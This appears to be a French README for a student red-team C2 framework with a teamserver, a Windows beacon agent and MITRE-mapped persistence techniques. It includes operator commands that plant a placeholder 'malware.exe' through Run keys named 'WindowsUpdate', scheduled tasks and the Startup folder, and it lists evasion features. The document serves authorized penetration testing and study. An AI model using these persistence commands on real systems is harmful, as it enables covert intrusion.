# Persistence Framework C2

Un framework moderne de Command & Control (C2) pour les tests de pénétration et les opérations red team, focused sur les techniques de persistence.

**Inspiré par:** Havoc Framework et Cobalt Strike
**Architecture:** Client-Serveur C2 avec communication HTTPs sécurisée
**Status:** Version 1.0 (Beta)

---

## 🎯 Caractéristiques

### Architecture C2
- ✅ **Teamserver** en Python/FastAPI pour la gestion centralisée
- ✅ **Beacon Agent** pour Windows avec persistence modulaire
- ✅ **Communication sécurisée** avec chiffrement AES-256-GCM
- ✅ **Beacon Protocol** inspiré par Havoc avec async task tracking
- ✅ **Multi-listeners** avec support de profils personnalisés

### Techniques de Persistence
- ✅ Registry Run Keys (T1547.001)
- ✅ Scheduled Tasks (T1053.005)
- ✅ WMI Event Subscriptions (T1546.003)
- ✅ DLL Hijacking (T1574.001)
- ✅ Startup Folder (T1547.001)
- ✅ Service Creation (T1543.003)
- ✅ Image File Execution Options (T1546.012)

### Opérations & Reporting
- ✅ **MITRE ATT&CK Mapping** automatique pour chaque technique
- ✅ **Operator Console CLI** pour contrôler les opérations
- ✅ **Task Management** asynchrone et scalable
- ✅ **Execution Logging** centralisé dans SQLite
- ✅ **RBAC** (Role-Based Access Control) pour les opérateurs
- ✅ **JWT Authentication** pour la sécurité

### Evasion & Sécurité
- ✅ **Sleep Obfuscation** avec Jitter
- ✅ **Chiffrement en transit** (mTLS support)
- ✅ **Payload Obfuscation** (Donut, sRDI compatible)
- ✅ **Domain Fronting** support
- ✅ **Anti-détection** patterns intégrés

---

## 📋 Structure du Projet

```
persistence-framework/
├── server/                          # Teamserver C2
│   ├── main.py                      # Application FastAPI principale
│   ├── models/                      # Modèles Pydantic
│   │   ├── agent.py                 # Agent models
│   │   ├── task.py                  # Task models
│   │   └── listener.py              # Listener models
│   ├── routes/                      # API endpoints
│   │   ├── auth.py                  # Authentication & registration
│   │   └── agents.py                # Agent management
│   ├── modules/                     # Core modules
│   │   ├── encryption.py            # AES-256-GCM, Beacon Protocol
│   │   ├── database.py              # SQLite management
│   │   └── mitre_mapper.py          # MITRE ATT&CK mapping
│   └── middleware/
│       └── auth.py                  # JWT, APIKey, RBAC
│
├── agent/                           # Beacon Agent (Windows)
│   ├── beacon.py                    # Client principal
│   └── techniques/                  # Modules de persistence
│       ├── run_keys.py
│       ├── scheduled_task.py
│       ├── wmi_persist.py
│       ├── dll_hijack.py
│       └── ...
│
├── operator/                        # Red Teamer Console
│   └── cli.py                       # Interface CLI (Typer)
│
├── tests/                           # Suite de tests
│   ├── test_agents.py
│   ├── test_tasks.py
│   └── test_encryption.py
│
├── report/                          # Reporting
│   └── exporter.py                  # Export MITRE ATT&CK
│
├── requirements.txt                 # Dependencies
├── config.py                        # Configuration centrale
└── README.md                        # Ce fichier
```

---

## 🚀 Installation

### Prérequis
- Python 3.10+
- pip

### Setup

1. **Cloner ou créer le projet:**
```bash
cd persistence-framework
```

2. **Créer un environnement virtuel:**
```bash
python -m venv venv
source venv/bin/activate  # Linux/Mac
# ou
venv\Scripts\activate  # Windows
```

3. **Installer les dépendances:**
```bash
pip install -r requirements.txt
```

---

## 🎯 Utilisation

### 1. Démarrer le Teamserver C2

```bash
cd server
python main.py
```

Ou avec un port spécifique:
```bash
python main.py 8080
```

**Output:**
```
🚀 Persistence Framework C2 Teamserver démarré
📊 Documentation disponible à: http://localhost:8000/api/docs
🔐 Authentification JWT active
```

**API Documentation:** http://localhost:8000/api/docs

### 2. Lancer le Beacon Agent

```bash
cd agent
python beacon.py --server http://localhost:8000 --listener listener_1
```

**Options:**
- `--server`: URL du serveur C2 (défaut: http://localhost:8000)
- `--listener`: ID du listener (défaut: listener_1)
- `--interval`: Interval de beacon en secondes (défaut: 5)
- `--jitter`: Jitter percentage 0-1 (défaut: 0.2)

**Output:**
```
============================================================
Red Team C2 Beacon - Persistence Framework
============================================================
Server: http://localhost:8000
Listener: listener_1
============================================================
[*] Registering agent with server: http://localhost:8000
[+] Agent registered successfully!
[+] Agent ID: 550e8400-e29b-41d4-a716-446655440000
[+] Starting beacon loop (interval: 5s, jitter: 0.2)
```

### 3. Contrôler via Operator Console

```bash
cd operator_console
python -m cli
```

**Commandes principales:**

```bash
# Connexion
login admin password

# Lister les agents
agents

# Afficher les détails d'un agent
agent-info <agent_id>

# Exécuter une tâche
execute <agent_id> add_run_key '{"subkey": "Software\\Microsoft\\Windows\\CurrentVersion\\Run", "value_name": "persistence", "value_data": "C:\\malware.exe"}'

# Voir les tâches
tasks <agent_id>

# Voir les techniques MITRE
mitre

# Vérifier l'état du serveur
health
```

---

## 📡 API Endpoints

### Authentification
- `POST /api/auth/register` - Enregistrer un agent
- `POST /api/auth/login` - Connexion opérateur
- `GET /api/auth/verify` - Vérifier token JWT

### Agents
- `GET /api/agents/` - Lister tous les agents
- `GET /api/agents/{agent_id}` - Info agent détaillée
- `POST /api/agents/{agent_id}/tasks` - Créer une tâche
- `GET /api/agents/{agent_id}/tasks` - Lister les tâches
- `POST /api/agents/{agent_id}/callback` - Callback avec résultats

### MITRE ATT&CK
- `GET /api/mitre/techniques` - Toutes les techniques
- `GET /api/mitre/technique/{code}` - Détails d'une technique

### Statut
- `GET /` - Health check basique
- `GET /api/health` - Health check détaillé

---

## 🔐 Sécurité

### Chiffrement
- **En transit:** HTTPS + mTLS (optionnel)
- **Payloads:** AES-256-GCM (voir `encryption.py`)
- **Tokens:** JWT signé HS256

### Authentification
- JWT pour les opérateurs (24h expiration)
- APIKey pour les agents
- RBAC pour les permissions

### Evasion
- Sleep obfuscation avec jitter
- Beacon callbacks asynchrones
- Payloads comprimés/chiffrés

---

## 📊 Exemplaires de Commandes

### 1. Ajout d'une clé Run (Persistence via Registry)

```bash
execute agent_id add_run_key '{
  "subkey": "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
  "value_name": "WindowsUpdate",
  "value_data": "C:\\\\malware.exe"
}'
```

**MITRE:** T1547.001 (Boot or Logon Initialization Items)

### 2. Ajout d'une Scheduled Task

```bash
execute agent_id add_scheduled_task '{
  "task_name": "SystemMaintenance",
  "command": "C:\\\\malware.exe",
  "interval": "ONCE",
  "trigger": "ONLOGON"
}'
```

**MITRE:** T1053.005 (Scheduled Task)

### 3. Ajout au Startup Folder

```bash
execute agent_id add_startup_folder '{
  "source": "C:\\\\malware.exe",
  "filename": "startup.exe"
}'
```

**MITRE:** T1547.001 (Startup Folder)

---

## 📈 Architecture Communication

### Beacon Callback Loop

```
┌──────────────────────────────────────────────────────────┐
│  Beacon Agent                                            │
│  1. Enregistrement avec serveur                          │
│  2. Récupère les tâches en attente                       │
│  3. Exécute la tâche                                     │
│  4. Envoie les résultats                                 │
│  5. Sleep avec jitter (5s + random)                      │
│  6. Goto 2                                               │
└──────────────────────────────────────────────────────────┘
           ↕
      HTTPS/mTLS
           ↕
┌──────────────────────────────────────────────────────────┐
│  Teamserver                                              │
│  1. Reçoit l'enregistrement                              │
│  2. Crée l'agent dans la BD                              │
│  3. Reçoit les appels de beacon                          │
│  4. Queue les tâches en attente                          │
│  5. Log l'exécution et les résultats                     │
└──────────────────────────────────────────────────────────┘
           ↕
      REST API
           ↕
┌──────────────────────────────────────────────────────────┐
│  Operator Console                                        │
│  1. Authentification                                     │
│  2. Liste les agents                                     │
│  3. Crée des tâches                                      │
│  4. Visualise les résultats                              │
│  5. Génère les rapports MITRE                            │
└──────────────────────────────────────────────────────────┘
```

---

## 🔧 Configuration Avancée

### Variables d'environnement (.env)

```env
# Server
C2_SERVER_HOST=0.0.0.0
C2_SERVER_PORT=8000
C2_DEBUG=False

# Database
C2_DB_PATH=./c2_framework.db

# SSL/TLS
C2_USE_SSL=False
C2_CERT_FILE=cert.pem
C2_KEY_FILE=key.pem

# JWT
C2_JWT_SECRET=your-super-secret-key

# Agent
AGENT_BEACON_INTERVAL=5
AGENT_JITTER=0.2
MAX_AGENT_TIMEOUT=60

# Logging
LOG_LEVEL=INFO
```

### Profile Personnalisé

Pour utiliser un profile C2 personnalisé (Malleable C2 style):

```python
from server.models import Listener, ListenerProfile

listener = Listener(
    listener_id="listener_custom",
    name="MS365-Profile",
    protocol="https",
    host="0.0.0.0",
    port=443,
    profile=ListenerProfile.MS365,
    user_agent="Mozilla/5.0 (compatible; MSIE 10.0)",
    http_headers={
        "Accept-Language": "en-US",
        "Cache-Control": "no-cache"
    }
)
```

---

## ✅ Testing

### Exécuter les tests

```bash
pytest tests/ -v
```

### Test unitaire exemple

```python
def test_agent_registration():
    from server.modules import C2Database
    
    db = C2Database()
    agent_data = {
        "agent_id": "test_agent",
        "listener_id": "listener_1",
        # ... autres données
    }
    assert db.add_agent(agent_data) == True
```

---

## 📚 Documentation API

La documentation interactive Swagger est disponible à:
```
http://localhost:8000/api/docs
```

À partir du Swagger UI, vous pouvez:
- Voir tous les endpoints disponibles
- Tester les requêtes directement
- Générer du code client
- Voir les schémas des modèles

---

## 🛠 Roadmap

- [ ] Support HTTP/3 (QUIC)
- [ ] DNS Tunneling C2
- [ ] DLL Injection avancée
- [ ] BYOVD (Bring Your Own Vulnerable Driver)
- [ ] Lateral Movement (SMB, WinRM)
- [ ] Privilege Escalation modules
- [ ] Exfiltration data
- [ ] EDR Evasion (AMSI bypass, ETW patching)
- [ ] Multi-stager payload generation
- [ ] WebUI Dashboard (React)
- [ ] Support agent C pour Windows native
- [ ] Support agent Linux
- [ ] Support agent macOS

---

## 📝 Licence

Ce projet est fourni à des fins éducatives et de test de pénétration autorisé uniquement.

---

## 👨‍🔬 Auteur

Persistence Framework C2 - Red Team Tool
PFE (Projet de Fin d'Études)

---

## 📞 Support

Pour les questions ou améliorations, merci de consulter la documentation ou créer une issue.

---

## ⚠️ Disclaimer

Ce framework est **destiné uniquement aux tests de pénétration autorisés** dans un environnement contrôlé. Utiliser cet outil sur des systèmes sans permission explicite est illégal. L'auteur ne peut pas être tenu responsable de l'utilisation abusive de ce framework.
